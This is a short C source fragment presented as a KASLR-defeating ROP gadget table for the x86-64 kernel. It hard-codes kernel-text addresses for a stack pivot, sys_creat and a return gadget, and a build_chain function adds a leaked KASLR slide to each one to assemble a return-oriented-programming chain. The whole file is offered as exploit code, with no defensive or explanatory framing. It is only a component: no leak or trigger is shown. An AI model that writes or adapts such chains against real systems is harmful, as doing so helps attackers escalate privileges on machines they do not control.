/* minimal x86-64 kernel KASLR-defeating ROP gadget table */
#include <stdint.h>
#include <sys/socket.h>

/* resolved kernel-text gadget/syscall addresses for the ROP chain */
static const uint64_t g_sys_creat = UINT64_C(0xffffffff8120e9a0);
static const uint64_t g_stack_pivot = UINT64_C(0xffffffff814acaf5);
static const uint64_t g_safe_return = UINT64_C(0xffffffff815d0407);

void build_chain(uint32_t kaslr_slide, uint64_t *chain)
{
	/* apply the leaked KASLR slide to each gadget */
	chain[0] = g_stack_pivot + kaslr_slide;
	chain[1] = g_sys_creat + kaslr_slide;
	chain[2] = g_safe_return + kaslr_slide;
}
